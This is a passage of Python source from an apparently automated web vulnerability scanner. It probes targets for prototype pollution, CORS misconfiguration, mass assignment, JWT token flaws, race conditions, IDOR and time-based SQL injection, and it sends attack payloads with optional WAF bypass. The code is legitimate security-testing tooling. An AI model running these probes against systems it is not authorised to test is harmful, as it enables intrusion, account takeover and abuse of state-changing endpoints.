                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"sspp json-pollute error on {canonical_url}: {e}")
                return None
            last_resp['resp'] = r
            return r.text or ''

        def _send_query(fragment):
            sep = '&' if '?' in canonical_url else '?'
            poisoned_url = f"{canonical_url}{sep}{fragment}"
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.get(
                    poisoned_url, timeout=self.http_timeout,
                    verify=_VERIFY_TLS, allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"sspp query-pollute error on {canonical_url}: {e}")
                return None
            last_resp['resp'] = r
            return r.text or ''

        def pollute(technique, key, marker, fragment):
            if technique == _PPTechnique.PROTO_JSON:
                return _send_json(fragment)
            # query-based techniques (PROTO_QUERY, CONSTRUCTOR_CHAIN, PROTO_DOT)
            return _send_query(fragment)

        def probe():
            # Follow-up MUST NOT carry the marker anywhere; a bare GET on
            # the canonical URL is the right shape (cookies / session go
            # along, which is exactly what we want — same worker).
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.get(canonical_url, timeout=self.http_timeout,
                                     verify=_VERIFY_TLS, allow_redirects=True)
                return r.text or ''
            except Exception as e:
                logger.debug(f"sspp probe error on {canonical_url}: {e}")
                return None

        finding = probe_and_confirm_pp(pollute, probe, baseline_body=baseline_body)
        if not finding:
            return

        endpoint = {'url': canonical_url, 'method': 'POST'}
        param = {'name': '<body>'}
        resp = last_resp['resp']
        self._record_context_finding('prototype_pollution', endpoint, param,
                                      self._PPFindingAdapter(finding), resp)

    class _CORSFindingAdapter:
        """Adapter: CORSFinding carries technique + sent_origin + acao_value;
        the shared recorder expects .payload, so we synthesise it from the
        sent origin (the attacker-controlled input that produced the finding)."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = f"Origin: {finding.sent_origin}"
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _cors_context_scan_once(self, url):
        """Probe CORS misconfiguration ONCE per endpoint URL.

        Sends 5 crafted Origin headers (reflect / null / suffix / prefix /
        subdomain-wild) + one OPTIONS preflight. Reads ONLY response
        headers (ACAO + ACAC); no body parsing, no baseline. Confirmed
        findings are cumulative — a lax server exposes several patterns
        at once and we want to record each (chain planner input).
        """
        if not hasattr(self, '_cors_probed'):
            self._cors_probed = set()
        canonical_url = self.normalize_url(url) or url
        if canonical_url in self._cors_probed:
            return
        self._cors_probed.add(canonical_url)

        if self._is_circuit_broken(canonical_url, '<origin>'):
            return

        last_resp = {'resp': None}

        def send(origin, method):
            headers = {'Origin': origin}
            if method == 'OPTIONS':
                headers['Access-Control-Request-Method'] = 'GET'
                headers['Access-Control-Request-Headers'] = 'authorization,content-type'
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.request(
                    method, canonical_url, headers=headers,
                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=False,  # a redirect strips CORS context
                )
            except Exception as e:
                logger.debug(f"cors probe error on {canonical_url}: {e}")
                return None
            last_resp['resp'] = r
            return _CORSHeaders.from_headers(r.status_code, r.headers)

        findings = probe_and_confirm_cors(send, canonical_url)
        if not findings:
            return

        endpoint = {'url': canonical_url, 'method': 'GET'}
        param = {'name': '<origin>'}
        resp = last_resp['resp']
        for finding in findings:
            self._record_context_finding('cors', endpoint, param,
                                          self._CORSFindingAdapter(finding), resp)

    class _MAFindingAdapter:
        """Adapter: MAFinding carries technique + injected_field +
        injected_value; the shared recorder expects .payload, so we
        synthesise ``<field>=<value>``."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = f"{finding.injected_field}={finding.injected_value}"
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _mass_assignment_scan_once(self, endpoint, param):
        """Mass-assignment probe — ONE-SHOT per endpoint, gated on
        POST/PATCH/PUT. Uses the discovery-captured param dict as the
        baseline payload; the module augments it with one sensitive
        field at a time.
        """
        base_url = endpoint['url']
        method = (endpoint.get('method') or 'POST').upper()
        if method not in ('POST', 'PATCH', 'PUT'):
            return
        # Dedup across the whole scan at endpoint granularity.
        if not hasattr(self, '_ma_tested_endpoints'):
            self._ma_tested_endpoints = set()
        key = self.normalize_url(base_url) or base_url
        if key in self._ma_tested_endpoints:
            return
        self._ma_tested_endpoints.add(key)
        if self._is_circuit_broken(base_url, param.get('name', '')):
            return

        # Baseline payload: the real form the discovery captured.
        baseline_fields = {
            p['name']: effective_param_value(p, '')
            for p in endpoint.get('parameters', [])
            if p.get('name')
        }
        if not baseline_fields:
            # No known fields to augment — can't build a minimal-diff
            # probe, skip (any field added would look like a 400).
            return

        ctype = (endpoint.get('content_type') or '').lower()
        body_type = (endpoint.get('body_type') or '').lower()
        is_json = body_type == 'json' or 'application/json' in ctype

        # Shared state so read() can hit the resource the last submit()
        # created (via Location: header on 201, or a JSON "id" field on 200).
        last_sub = {'resource_url': None}

        def _resource_hint(response, body_text):
            loc = ''
            try:
                loc = (response.headers.get('Location') or '').strip()
            except Exception:
                loc = ''
            if loc:
                try:
                    return urllib.parse.urljoin(base_url, loc)
                except Exception:
                    return None
            # Heuristic fallback: JSON body carrying ``"id": <n>`` / ``"id":"<s>"``.
            m = re.search(r'"id"\s*:\s*"?([A-Za-z0-9_-]{1,64})"?', body_text or '')
            if m:
                rid = m.group(1)
                sep = '/' if not base_url.endswith('/') else ''
                return f"{base_url}{sep}{rid}"
            return None

        def submit(payload_dict):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                if is_json:
                    r = self.session.request(
                        method, base_url, json=payload_dict,
                        timeout=self.http_timeout, verify=_VERIFY_TLS,
                        allow_redirects=True,
                    )
                else:
                    r = self.session.request(
                        method, base_url, data=payload_dict,
                        timeout=self.http_timeout, verify=_VERIFY_TLS,
                        allow_redirects=True,
                    )
                body = r.text or ''
                last_sub['resource_url'] = _resource_hint(r, body)
                return _MASubmitResult(status=r.status_code, body=body)
            except Exception as e:
                logger.debug(f"mass-assignment submit error: {e}")
                return None

        def read():
            # Prefer the resource the last submit() created (Location /
            # JSON id). Fall back to a bare GET on base_url: on REST list
            # endpoints the new row may appear in the collection, on
            # PATCH/PUT the resource IS base_url.
            target_url = last_sub.get('resource_url') or base_url
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.get(target_url, timeout=self.http_timeout,
                                     verify=_VERIFY_TLS, allow_redirects=True)
                if r.status_code // 100 != 2:
                    return None
                return r.text or ''
            except Exception as e:
                logger.debug(f"mass-assignment read error: {e}")
                return None

        finding = probe_and_confirm_mass_assignment(submit, baseline_fields, read=read)
        if not finding:
            return
        self._record_context_finding('mass_assignment', endpoint, param,
                                      self._MAFindingAdapter(finding), None)

    class _JWTFindingAdapter:
        """JWTFinding has .token + .confirmation; expose .payload for the
        shared recorder (we display the mutated token as the payload)."""
        def __init__(self, finding):
            self.technique = finding.technique
            # Token is long; truncate for readability. The full token is
            # kept in evidence.
            tok = finding.token or ''
            self.payload = (tok[:60] + '…') if len(tok) > 60 else tok
            self.confidence = finding.confidence
            self.evidence = (f"confirmation={finding.confirmation.value}; "
                             f"{finding.evidence}")

    def _extract_session_jwt(self):
        """Pull a JWT out of the current session's Authorization header.
        Returns the raw token string or None (not a valid 3-part JWT)."""
        auth = (self.session.headers.get('Authorization') or '').strip()
        if not auth.lower().startswith('bearer '):
            return None
        token = auth[7:].strip()
        if _split_jwt(token) is None:
            return None
        return token

    def _jwt_context_scan_once(self, sentinel_url):
        """Scanner-wide JWT security probe. Fires ONCE per scan.

        Preconditions:
          * the session already carries a valid JWT in Authorization: Bearer;
          * ``sentinel_url`` returned 200 WITH that token;
          * the same URL returns non-200 WITHOUT any token (viable sentinel
            for ``verify(token) -> VerifyResponse``).
        Every mutated token is replayed against the sentinel via a per-call
        headers override so the session's own token is NEVER mutated.
        """
        if getattr(self, '_jwt_probed', False):
            return
        original_token = self._extract_session_jwt()
        if not original_token:
            self._jwt_probed = True  # never going to be viable this scan
            return

        # Probe without any token to make sure the sentinel is actually
        # auth-gated. A 200 with and a 200 without means the endpoint is
        # public: useless as a sentinel, abort (silently try the next URL).
        try:
            if self.rate_limiter:
                self.rate_limiter.wait()
            no_auth = self.session.get(
                sentinel_url, timeout=self.http_timeout,
                verify=_VERIFY_TLS, allow_redirects=True,
                # Empty header string overrides the session's Authorization
                # for this one call; requests will not send the header.
                headers={'Authorization': ''},
            )
        except Exception as e:
            logger.debug(f"jwt sentinel no-auth probe failed: {e}")
            return
        if no_auth.status_code == 200:
            return  # keep looking for a better sentinel

        # Mark as probed only when we commit to running the full probe.
        self._jwt_probed = True

        def verify(token):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.get(
                    sentinel_url, timeout=self.http_timeout,
                    verify=_VERIFY_TLS, allow_redirects=True,
                    headers={'Authorization': f'Bearer {token}'},
                )
            except Exception as e:
                logger.debug(f"jwt verify error: {e}")
                return None
            return _JWTVerifyResponse(status=r.status_code, body=r.text or '')

        # OOB wiring for jku tier. Same async pattern as file_upload / xxe:
        # the callback lands post-scan in _finalize_oob.
        oob_host, oob_token = None, None
        domain = self._ensure_oob()
        if domain:
            oob_token = secrets.token_hex(5)
            oob_host = f"{oob_token}.{domain}"
            self._oob_canaries[oob_token] = {
                'endpoint': sentinel_url, 'param': '<Authorization>',
                'vuln_type': 'jwt',
            }

        finding = probe_and_confirm_jwt(
            verify, original_token,
            oob_host=oob_host, oob_token=oob_token,
            oob_hit=(lambda _t: False),
        )
        if not finding:
            return

        endpoint = {'url': sentinel_url, 'method': 'GET'}
        param = {'name': '<Authorization>'}
        self._record_context_finding('jwt', endpoint, param,
                                      self._JWTFindingAdapter(finding), None)

    # Conservative path heuristic for the race-condition detector. The goal is
    # NOT to maximise detection rate but to avoid firing 10 parallel state-
    # changing requests at an endpoint that merely LOOKS stateful. Keep the
    # list narrow; expand only when run-time telemetry justifies it.
    _RACE_PATH_HEURISTIC_RE = re.compile(
        r"/(?:redeem|coupon|promo|voucher|vote|like|dislike|follow|unfollow|"
        r"purchase|buy|checkout|withdraw|transfer|claim|apply|activate|"
        r"cancel|submit|verify-?otp)\b",
        re.I,
    )

    class _RaceFindingAdapter:
        """RaceFinding has no .payload; synthesise one from technique +
        parallelism + successes so the recorder shows what fired."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = (f"parallelism={finding.parallelism} "
                            f"successes={finding.successes}")
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _race_context_scan_once(self, endpoint, param, baseline_text):
        """One-shot per-endpoint parallel-burst race probe.

        Only fires when the ENV flag is set (checked by caller) AND the
        endpoint passes the heuristic (POST/PUT/PATCH + path keyword). Uses
        parallelism=10 (half of the module default) to limit damage on
        legitimate state-changing endpoints.
        """
        base_url = endpoint['url']
        method = (endpoint.get('method') or 'POST').upper()
        if method not in ('POST', 'PUT', 'PATCH'):
            return
        if not self._RACE_PATH_HEURISTIC_RE.search(base_url):
            return
        # Dedup across the whole scan at endpoint granularity (NOT per param).
        if not hasattr(self, '_race_tested_endpoints'):
            self._race_tested_endpoints = set()
        key = self.normalize_url(base_url) or base_url
        if key in self._race_tested_endpoints:
            return
        self._race_tested_endpoints.add(key)
        if self._is_circuit_broken(base_url, param.get('name', '')):
            return

        # Build the state-change request using the parameter's current value
        # (the one the discovery captured). The semantic is: "replay the user's
        # own action N times in parallel and see if more than one succeeds".
        post_data = {
            p['name']: effective_param_value(p, '')
            for p in endpoint.get('parameters', [])
            if p.get('name')
        }

        def send():
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.request(
                    method, base_url, data=post_data,
                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"race send error: {e}")
                return None
            return _RaceResponseView(status=r.status_code, body=r.text or '')

        # is_success: 2xx response AND NOT a deny / already-done phrase. The
        # baseline is used only to reject "response looks exactly like the
        # pre-burst idempotent reply" when that is itself a deny.
        _DENY_PHRASES = re.compile(
            r"\b(?:already\s+(?:used|redeemed|claimed|applied)|"
            r"duplicate|invalid|expired|not\s+eligible|"
            r"limit\s+(?:reached|exceeded)|insufficient)\b", re.I,
        )

        def is_success(resp):
            if resp.status // 100 != 2:
                return False
            if _DENY_PHRASES.search(resp.body or ''):
                return False
            return True

        finding = probe_and_confirm_race(
            send, is_success, parallelism=10,
        )
        if not finding:
            return
        self._record_context_finding('race', endpoint, param,
                                      self._RaceFindingAdapter(finding), None)

    def _idor_context_scan(self, endpoint, param, baseline_text=None):
        """Context-aware IDOR scan merging the legacy ID-References dictionary
        with the structural confirmation from :mod:`core.detection.idor_context`.

        Candidate sources, in order:
          1. numeric_candidates / array_wrapped / removal_values (module-owned)
          2. Fuzzing/ID-References.txt entries loaded via the wordlist mapper
             when the legacy dispatch would have used them (preserves dictionary
             breadth so the merged detector is a strict superset of the old one)

        Confirmation rules live in confirm_candidate(): 2xx, diverges from the
        authenticated baseline, does NOT match the invalid-id guard rail. That
        rules out "same page for every id" apps the legacy dispatch mis-flagged.
        """
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False

        original_id = effective_param_value(param, '') or ''
        if not original_id:
            # No original id to establish a legitimate baseline — the context
            # driver would have to invent one, which defeats the FP guard.
            return False

        inject, last = self._make_inject(endpoint, param, keep_non_200=True)

        def _fetch(id_val):
            body = inject(str(id_val))
            if body is None:
                return None
            resp = last.get('response')
            status = getattr(resp, 'status_code', 0) if resp is not None else 0
            # Populate the request/final URL so idor_context can filter out
            # redirect-to-different-canonical-path FPs (public catalog).
            # ``resp.url`` is the FINAL URL after redirects (allow_redirects=True
            # in _make_inject); ``resp.history[0].url`` is the original request
            # URL when a redirect chain exists, otherwise request == final.
            req_url = fin_url = ''
            if resp is not None:
                fin_url = getattr(resp, 'url', '') or ''
                hist = getattr(resp, 'history', None) or []
                req_url = (getattr(hist[0], 'url', '') or '') if hist else fin_url
            return _IDORResponseView(
                status=status, body=body,
                request_url=str(req_url),
                final_url=str(fin_url),
            )

        # Dictionary-source candidates (SecLists ID-References + tech-specific).
        # Capped so a huge wordlist cannot blow the probe budget; the module
        # already tries numeric-adjacent + array-wrap + removal on its own.
        extra_candidates = []
        try:
            dict_payloads = self._collect_all_payloads('idor', endpoint=endpoint)
            for cand in dict_payloads[:40]:
                s = str(cand).strip()
                if s and s != original_id:
                    extra_candidates.append(s)
        except Exception as e:
            logger.debug(f"idor dictionary load failed: {e}")

        legit_baseline = _fetch(original_id)
        if legit_baseline is None:
            return False

        finding = probe_and_confirm_idor(
            _fetch, original_id,
            legit_baseline=legit_baseline,
            extra_candidates=extra_candidates or None,
        )
        if not finding:
            return False

        resp = last.get('response')
        self._record_context_finding('idor', endpoint, param,
                                      self._IDORFindingAdapter(finding), resp)
        return True

    @staticmethod
    def _build_zero_delay_variant(payload):
        """Produce a zero-delay twin of a time-based SQLi ``payload``.

        Used by the SLEEP(0) FP guard: when a time-based SQLi would be
        reported, the crawler re-probes with this twin. If the zero-delay
        request is ALSO slow, the original delay did not come from the
        payload — it came from a slow error path on the backend — and the
        finding is dropped before it ever gets logged.

        Returns None when the payload does not carry a parseable delay
        (the caller then keeps the original behaviour).
        """
        if not payload:
            return None
        # SLEEP(N) / pg_sleep(N) — accept an optional sign/decimal just in case
        m = re.search(
            r"\b(sleep|pg_sleep)\s*\(\s*(\d+(?:\.\d+)?)\s*\)",
            payload, re.IGNORECASE,
        )
        if m:
            return payload[:m.start(2)] + "0" + payload[m.end(2):]
        # MSSQL WAITFOR DELAY '0:0:N'
        m = re.search(
            r"waitfor\s+delay\s+'(\d+):(\d+):(\d+)'",
            payload, re.IGNORECASE,
        )
        if m:
            return payload[:m.start()] + "WAITFOR DELAY '0:0:0'" + payload[m.end():]
        # BENCHMARK(iterations, expr) — 1 iteration is ~instant
        m = re.search(r"\bbenchmark\s*\(\s*(\d+)", payload, re.IGNORECASE)
        if m:
            return payload[:m.start(1)] + "1" + payload[m.end(1):]
        return None

    def _time_based_sqli_survives_zero_reprobe(self, endpoint, param, payload,
                                               baseline_response_time):
        """Live FP guard for time-based SQLi findings.

        Sends a zero-delay twin of ``payload`` to the same endpoint/param
        and returns True iff the finding should survive. Semantics:

        * zero-delay twin returns fast (< ``max(baseline*2.0, baseline+2.0)``)
          → the original delay was payload-induced → KEEP.
        * zero-delay twin is ALSO slow → the path is slow regardless of
          the delay operator → REJECT as FP (the vidaxl case: SLEEP(5) took
          5.24s because the category-not-found page is itself slow to render
          under load, not because the backend executed SLEEP).
        * payload has no parseable delay → KEEP (can't reprobe meaningfully).
        * reprobe request errors → KEEP (never make FP guards lose findings
          to transient network errors).
        """
        twin = self._build_zero_delay_variant(payload)
        if twin is None or twin == payload:
            return True
        try:
            self.rate_limiter.wait()
            start = time.time()
            resp = self._send_raw_payload(endpoint, param, twin)
            elapsed = time.time() - start
            if resp is None:
                return True
        except Exception as e:
            logger.debug(f"zero-delay reprobe errored: {e}")
            return True
        slow_floor = max(baseline_response_time * 2.0,
                         baseline_response_time + 2.0)
        if elapsed >= slow_floor:
            logger.info(
                f"SQLi time-based FP guard rejects {endpoint.get('url')} "
                f"({param.get('name')}): zero-delay twin took {elapsed:.2f}s "
                f"(baseline {baseline_response_time:.2f}s, "
                f"floor {slow_floor:.2f}s) — slow error path, not SQLi"
            )
            return False
        return True

    def _build_path_segment_url(self, base_url, path_index, payload,
                                endpoint, param_name):
        """Build a test URL by REPLACING a path segment with the payload.

        Used for synthetic ``path_id_N`` / ``path_uuid_N`` / ``path_b64_N``
        params coined by ``analyze_path_segments_immediately``: the
        injection point is the segment itself, not a query key. Returns
        None if the index is out of range (stale endpoint data).

        The payload is URL-quoted and slashes are escaped so a traversal
        payload does not silently create extra segments before the handler
        even sees it; apps that strip ``%2F`` back to ``/`` are handled by
        the target's own routing, which is exactly what we want to probe.
        """
        parsed = urlparse(base_url)
        segments = parsed.path.split('/')
        # path.split('/') yields a leading '' for an absolute path; the
        # stored path_index counts only non-empty segments (see
        # analyze_path_segments_immediately).
        non_empty_positions = [i for i, s in enumerate(segments) if s]
        if path_index < 0 or path_index >= len(non_empty_positions):
            logger.debug(
                f"Stale path_index {path_index} on {base_url} "
                f"(only {len(non_empty_positions)} segments)"
            )
            return None
        target_pos = non_empty_positions[path_index]
        segments[target_pos] = urllib.parse.quote(payload, safe='')
        new_path = '/'.join(segments)
        test_url = parsed._replace(path=new_path).geturl()
        # Preserve other query params already on the URL; append the
        # endpoint's other parameters (kept as query keys even when the
        # primary param is a path segment, to reproduce the real request
        # shape seen during crawl).
        extras = []
        for p in endpoint.get('parameters', []):
            p_name = p.get('name', '')
            if not p_name or p_name == param_name:
                continue
            if p.get('location') == 'path':
                # Another path-segment param — don't mix it into the
                # query string; its injection is a separate test.
                continue
            p_value = effective_param_value(p, '')
            extras.append(
                f"{urllib.parse.quote(p_name)}={urllib.parse.quote(p_value)}"
            )
        if extras:
            sep = '&' if parsed.query else '?'
            test_url = f"{test_url}{sep}{'&'.join(extras)}"
        return test_url

    def test_single_payload(self, endpoint, param, payload, vuln_type, bypass=None,
                           baseline_response=None, baseline_response_time=0.0):
        """
        Test a single payload against an endpoint.

        Migliorie:
        - Rate limiting integrato
        - Performance monitoring
        - Error handling migliorato con eccezioni specifiche
        - Response cleanup automatico
        - Baseline comparison per differential analysis
        - Response time measurement per time-based detection
        """
        response = None
        try:
            # Issue #75: honor the Ctrl+C skip flag before issuing any
            # request so even the sequential bypass-retry path short-
            # circuits promptly instead of running every remaining payload.
            if getattr(self, '_skip_current_test', False):
                return False
            # Build test URL
            base_url = endpoint['url']
            param_name = param['name']

            # Circuit breaker: skip URLs with too many consecutive failures
            if self._is_circuit_broken(base_url, param_name):
                return False

            # Determine how to inject payload
            post_data = None
            method = endpoint.get('method', 'GET')

            # Path-segment injection (PR #174): a param with location=='path'
            # and a path_index must REPLACE the path segment at that index.
            # The historical code always appended the payload as a query
            # string (``?path_id_1=...``), which made every synthetic
            # path-segment "param" useless: apps ignored the unknown query
            # key and responded with the unchanged page. Live FP engine on
            # vidaxl: 30-140 payloads wasted per endpoint, all scored by
            # the verifier against a constant response.
            param_location = param.get('location', 'query')
            path_index = param.get('path_index')
            if method.upper() == 'GET' and param_location == 'path':
                if path_index is None:
                    # Fallback: location says 'path' but no index to rewrite.
                    # Refuse to query-inject — that is the FP shape we just
                    # got rid of. Skip the payload entirely.
                    logger.debug(
                        f"Skipping {param_name}: location=path but no "
                        f"path_index to rewrite on {base_url}"
                    )
                    return False
                test_url = self._build_path_segment_url(
                    base_url, path_index, payload, endpoint, param_name
                )
                if test_url is None:
                    return False
            elif method.upper() == 'GET':
                # GET request - add payload to URL parameters
                # Also include other form fields (e.g. Submit=Submit) which many apps require
                separator = '&' if '?' in base_url else '?'
                test_url = f"{base_url}{separator}{param_name}={urllib.parse.quote(payload)}"
                # Add other form parameters to GET URL (critical for forms like DVWA)
                for p in endpoint.get('parameters', []):
                    p_name = p.get('name', '')
                    if p_name and p_name != param_name:
                        p_value = effective_param_value(p, '')
                        test_url += f"&{urllib.parse.quote(p_name)}={urllib.parse.quote(p_value)}"
            elif param_location == 'path':
                # Path segments live in the URL, not in POST bodies. If the
                # endpoint method is POST but the param was synthesized for a
                # path segment, there is no sensible request shape — skip
                # rather than leaking the synthetic label into post_data.
                logger.debug(
                    f"Skipping {param_name}: location=path on POST endpoint {base_url}"
                )
                return False
            else:
                # POST request - build form data with payload
                test_url = base_url
                post_data = {param_name: payload}

                # Add other form fields from endpoint with their default values
                for p in endpoint.get('parameters', []):
                    p_name = p.get('name', '')
                    if p_name and p_name != param_name:
                        post_data[p_name] = effective_param_value(p, '')

            # Apply bypass if provided
            if bypass:
                request_params = self.bypass_manager.apply_bypass_to_request(
                    test_url, bypass, payload, endpoint.get('method', 'GET')
                )
                if not request_params:
                    return False
                # Ensure POST data is included for bypasses too
                if post_data and 'data' not in request_params:
                    request_params['data'] = post_data
            else:
                request_params = {
                    'url': test_url,
                    'method': endpoint.get('method', 'GET'),
                    'timeout': self.http_timeout,
                    'verify': False,
                    'allow_redirects': True
                }
                # Add POST data if this is a POST request
                if post_data:
                    request_params['data'] = post_data

            # ⚡ Rate limiting
            self.rate_limiter.wait()

            # Make request with timing measurement
            request_start = time.time()
            try:
                if request_params['method'].upper() == 'GET':
                    response = self.session.get(
                        request_params['url'],
                        headers=request_params.get('headers'),
                        timeout=request_params['timeout'],
                        verify=request_params['verify'],
                        allow_redirects=request_params['allow_redirects']
                    )
                else:
                    response = self.session.post(
                        request_params['url'],
                        headers=request_params.get('headers'),
                        data=request_params.get('data'),
                        timeout=request_params['timeout'],
                        verify=request_params['verify'],
                        allow_redirects=request_params['allow_redirects']
                    )

                # Incrementa contatore HTTP requests
                self.performance_monitor.increment_requests()

                # NON tracciare 403/429 come blocchi WAF durante il payload testing:
                # è normale ricevere 403 da WAF/IDS quando si testano payload di attacco.
                # Il WAF tracking globale resta attivo solo nel crawling (crawl_page).
                # Tracciamo solo 429 (rate limit) e 503 (service unavailable) come segnali
                # che il server è sovraccarico e dobbiamo rallentare.
                if response.status_code in (429, 503):
                    self._total_blocks += 1
                    if response.status_code == 429:
                        # Rate limited: rallenta un po' ma non abortire
                        time.sleep(2)

                # Issue #74: per-parameter WAF-block tracking for sustained-
                # block early-exit. If a parameter yields N consecutive 403/
                # 406/429 even after anti-WAF payloads have been tried, the
                # outer loop short-circuits the remaining payloads and marks
                # the parameter as blocked_unconfirmed instead of grinding
                # through 150 responses that will all be 403.
                if response.status_code in (403, 406, 429):
                    self._record_waf_block(base_url, param_name)
                else:
                    self._reset_waf_block(base_url, param_name)

                # Reset error count on success (circuit breaker)
                self._reset_circuit(base_url, param_name)

                # Detect WAF/IDS block vs real session loss
                final_url = response.url if response.url else ''
                if final_url != request_params['url']:
                    final_url_lower = final_url.lower()

                    # PHPIDS/WAF redirect (security.php?phpids=...) - NOT session loss
                    # The payload was detected by the WAF but session is still valid
                    if 'phpids=' in final_url_lower or 'waf' in final_url_lower or 'blocked' in final_url_lower:
                        logger.debug(f"WAF/IDS blocked payload: {final_url}")
                        return False

                    # Redirect to login page — distinguish session loss from app behavior
                    login_indicators = ['login.php', 'signin', '/auth']
                    if any(ind in final_url_lower for ind in login_indicators):
                        auth_configured = bool(
                            self.auth_manager and self.auth_manager.auth_config
                        )
                        if not auth_configured:
                            # No auth was configured: the app is reacting to the payload
                            # itself (e.g. XPath/SQLi breaks app logic → PHP redirects).
                            # This is a behavioural anomaly worth noting, not a session loss.
                            logger.debug(
                                f"App redirect to login (no auth configured, likely "
                                f"payload-induced): {final_url}"
                            )
                            # Treat as a behavioural difference: return the response so
                            # callers can count it as an anomaly signal.
                            return response
                        # Auth IS configured — verify the session is actually gone
                        # before declaring loss (avoid false positives from app logic).
                        auth_check_url = getattr(self.auth_manager, 'auth_check_url', None)
                        if auth_check_url:
                            try:
                                probe = self.session.get(
                                    auth_check_url, timeout=8, verify=False,
                                    allow_redirects=True
                                )
                                if 'login' not in probe.url.lower():
                                    # Session is actually still valid — payload caused redirect
                                    logger.debug(
                                        f"Payload-induced login redirect (session intact): {final_url}"
                                    )
                                    return response
                            except Exception:
                                pass  # Can't verify — fall through to session-loss handling
                        logger.warning(f"Session lost: redirected to {final_url}")
                        if self._try_reauth():
                            if self.verbose:
                                print(f"      🔄 Session restored, retrying payload")
                        elif self.verbose:
                            print(f"      ⚠️ Session lost: redirected to {final_url}")
                        return False

                    # security.php WITHOUT phpids= could be the security settings page
                    # (e.g. DVWA redirects here when security level requires login)
                    if 'security.php' in final_url_lower and 'phpids' not in final_url_lower:
                        # Check if this is a login redirect by trying to access the original URL
                        logger.debug(f"Redirect to security.php (no phpids) - checking session validity")
                        return False

            except requests.Timeout:
                # Timeout can indicate time-based vulnerability (sleep/ping)
                elapsed = time.time() - request_start
                if vuln_type == 'rce' and elapsed >= 4.0:
                    logger.info(f"Timeout may indicate time-based RCE: {elapsed:.2f}s")
                else:
                    # Track consecutive timeouts for circuit breaker (per-param).
                    tripped = self._record_circuit_error(base_url, param_name)
                    if tripped and self.verbose:
                        print(f"      ⚡ Circuit breaker activated for "
                              f"{base_url} param={param_name!r}")
                logger.warning(f"Timeout testing payload on {base_url} param={param_name!r}")
                self.performance_monitor.increment_errors()
                self._track_global_error()
                return False
            except requests.ConnectionError as e:
                self._record_circuit_error(base_url, param_name)
                logger.warning(f"Connection error testing payload on {base_url} "
                               f"param={param_name!r}: {e}")
                self.performance_monitor.increment_errors()
                self._track_global_error()
                return False
            except requests.RequestException as e:
                logger.error(f"Request error testing payload on {base_url}: {e}")
                self.performance_monitor.increment_errors()
                self._track_global_error()
                return False

            response_time = time.time() - request_start

            # Analyze response for vulnerability indicators (with baseline and timing)
            vulnerability_detected = self.analyze_response_for_vulnerability(
                response, payload, vuln_type, bypass,
                baseline_response=baseline_response,
                response_time=response_time,
                baseline_response_time=baseline_response_time,
            )
            
            if vulnerability_detected:
                # Live FP guard: on a SQLi time-based finding, re-probe with
                # a zero-delay twin of the payload. The vidaxl scan raised
                # three CRITICAL SQLi on path_id_1 because the error page
                # rendered in ~5s under load — an offline curl with SLEEP(0..10)
                # showed the path returns in <250ms and ignores the payload
                # entirely. The twin check catches that class of FP without
                # loosening the verifier's existing guards.
                if vuln_type == 'sqli' and _payload_is_time_based(payload):
                    if not self._time_based_sqli_survives_zero_reprobe(
                        endpoint, param, payload, baseline_response_time
                    ):
                        return False

                # Incrementa contatore vulnerabilità
                self.performance_monitor.increment_vulnerabilities()

                # Record successful test
                test_result = {
                    'endpoint': endpoint['url'],
                    'parameter': param_name,
                    'vulnerability_type': vuln_type,
                    'payload': payload,
                    'bypass_used': bypass['type'] if bypass else None,
                    'response_status': response.status_code,
                    'response_length':  len(response.content),
                    'timestamp': time.strftime('%H:%M:%S'),
                    'confidence': 85 if bypass else 75,
                    # Carry param location + path_index so the end-of-scan
                    # summary (which only sees the result dict) can emit a
                    # path-aware Verify hint for synthetic path-segment labels.
                    'param_location': param.get('location'),
                    'path_index': param.get('path_index'),
                }

                self.results['vulnerability_test_results'].append(test_result)

                # ✅ SALVA IMMEDIATAMENTE SU FILE CON TUTTI I DETTAGLI
                self.vuln_logger.log_vulnerability(
                    endpoint=endpoint['url'],
                    parameter=param_name,
                    payload=payload,
                    vulnerability_type=vuln_type,  # XSS, SQLI, LFI, RCE, etc.
                    bypass_used=bypass['type'] if bypass else None,
                    response_status=response.status_code,
                    response_length=len(response.content),
                    method=request_params['method'],  # Passa il metodo reale utilizzato
                    headers=dict(response.request.headers),  # Usa gli header della richiesta effettiva
                    confidence=85 if bypass else 75,
                    param_location=param.get('location'),
                    path_index=param.get('path_index'),
                )

                self._print_vuln_box(
                    vuln_type, endpoint['url'], param_name,
                    endpoint.get('method', 'GET'), payload,
                    response.status_code, len(response.content),
                    85 if bypass else 75,
                    bypass_type=(bypass['type'] if bypass else None),
                    param_location=param.get('location'),
                    path_index=param.get('path_index'),
                )

                return True

            elif self.verbose:
                bypass_info = f" + {bypass['type']}" if bypass else ""
                # Issue #103: raised from 30→200 so the payload shown is
                # grep-able and replay-able in most cases (SQLi/XSS payloads
                # typically <150 chars). Longer polyglots still truncate but
                # with a visible length hint.
                shown = payload if len(payload) <= 200 else f"{payload[:200]}... [+{len(payload) - 200} chars]"
                print(f"      ⚪ {shown}{bypass_info} → {response.status_code}")

            return False

        except Exception as e:
            logger.error(f"Unexpected error in test_single_payload: {e}", exc_info=True)
            self.performance_monitor.increment_errors()
            if self.verbose:
                print(f"      ❌ Error testing payload: {e}")
            return False

        finally:
            # ✅ CLEANUP: Chiudi response object per evitare memory leak
            if response is not None:
                try:
                    response.close()
                except:
